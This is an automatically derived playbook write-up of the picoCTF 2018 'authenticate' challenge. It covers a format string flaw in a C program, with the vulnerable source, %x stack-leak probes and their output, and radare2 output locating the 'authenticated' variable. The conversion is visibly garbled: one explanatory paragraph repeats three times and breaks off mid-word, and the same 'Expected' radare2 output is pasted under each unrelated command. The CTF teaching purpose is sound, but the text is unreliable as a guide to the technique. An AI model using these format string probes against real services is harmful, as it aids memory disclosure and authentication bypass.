# authenticate

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EAF18B7D308367E7`
> Repository: PlatyPew/picoctf-2018-writeup
> Original path: Binary Exploitation/authenticate/README.md
> Source: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/authenticate/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

Can you authenticate to this service and get the flag? Connect with nc 2018shell1.picoctf.com 27114. Source.

## Concept

Can you authenticate to this service and get the flag? Connect with nc 2018shell1.picoctf.com 27114. Source.

## Objective

Reproduce the documented solution for authenticate and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

netcat

## Phases

### exploitation: Solution

Looking at the source code, there appears to be some sort of authentication service, with no actual way to authenticate. We can see that there's an _authenticated_ variable, which is set to _0_, and never changed anywhere in the code. We also notice that there is possibly a form of format string vulnerability. We can try running the binary and inputting _%x_ to see if any values from the stack leaks. Let's find out where the authenticated varialbe is located and its corresponding value. Looks li

```c
int main(int argc, char **argv) {
	char buf[64];
	printf("Would you like to read the flag? (yes/no)\n");

	fgets(buf, sizeof(buf), stdin);

	if (strstr(buf, "no") != NULL) {
		printf("Okay, Exiting...\n");
		exit(1);
	}
	else if (strstr(buf, "yes") == NULL) {
		puts("Received Unknown Input:\n");
		printf(buf); // Format String Vulnerability
	} 
	read_flag();
}
```

**Expected:** [0x08048560]> s obj.authenticated 
[0x0804a04c]> px 4
- offset -   0 1  2 3  4 5  6 7  8 9  A B  C D  E F  0123456789ABCDEF
0x0804a04c  0000 0000                                ....
[0x0804a04c]> s
0x804a04c

### exploitation: Solution (command 2)

Looking at the source code, there appears to be some sort of authentication service, with no actual way to authenticate. We can see that there's an _authenticated_ variable, which is set to _0_, and never changed anywhere in the code. We also notice that there is possibly a form of format string vulnerability. We can try running the binary and inputting _%x_ to see if any values from the stack leaks. Let's find out where the authenticated varialbe is located and its corresponding value. Looks li

```bash
./auth
Would you like to read the flag? (yes/no)
%x%x
Received Unknown Input:

80489a6f7f235c0
Sorry, you are not *authenticated*!
```

**Expected:** [0x08048560]> s obj.authenticated 
[0x0804a04c]> px 4
- offset -   0 1  2 3  4 5  6 7  8 9  A B  C D  E F  0123456789ABCDEF
0x0804a04c  0000 0000                                ....
[0x0804a04c]> s
0x804a04c

### exploitation: Solution (command 3)

Looking at the source code, there appears to be some sort of authentication service, with no actual way to authenticate. We can see that there's an _authenticated_ variable, which is set to _0_, and never changed anywhere in the code. We also notice that there is possibly a form of format string vulnerability. We can try running the binary and inputting _%x_ to see if any values from the stack leaks. Let's find out where the authenticated varialbe is located and its corresponding value. Looks li

```bash
./auth
Would you like to read the flag? (yes/no)
AAAA %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x %x
Received Unknown Input:

AAAA 80489a6 f7f5b5c0 804875a 0 c30000 0 fffd3ff4 0 0 0 41414141 20782520 25207825 78252078 20782520 25207825 78252078 20782520 25207825 Sorry, you are not *authenticated*!
```

**Expected:** [0x08048560]> s obj.authenticated 
[0x0804a04c]> px 4
- offset -   0 1  2 3  4 5  6 7  8 9  A B  C D  E F  0123456789ABCDEF
0x0804a04c  0000 0000                                ....
[0x0804a04c]> s
0x804a04c

## Source

- Repository: `PlatyPew/picoctf-2018-writeup`
- Path: `Binary Exploitation/authenticate/README.md`
- Commit: `ad54bf8c5fc919c35f93be749184c78db6deb7ef`
- URL: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Binary%20Exploitation/authenticate/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
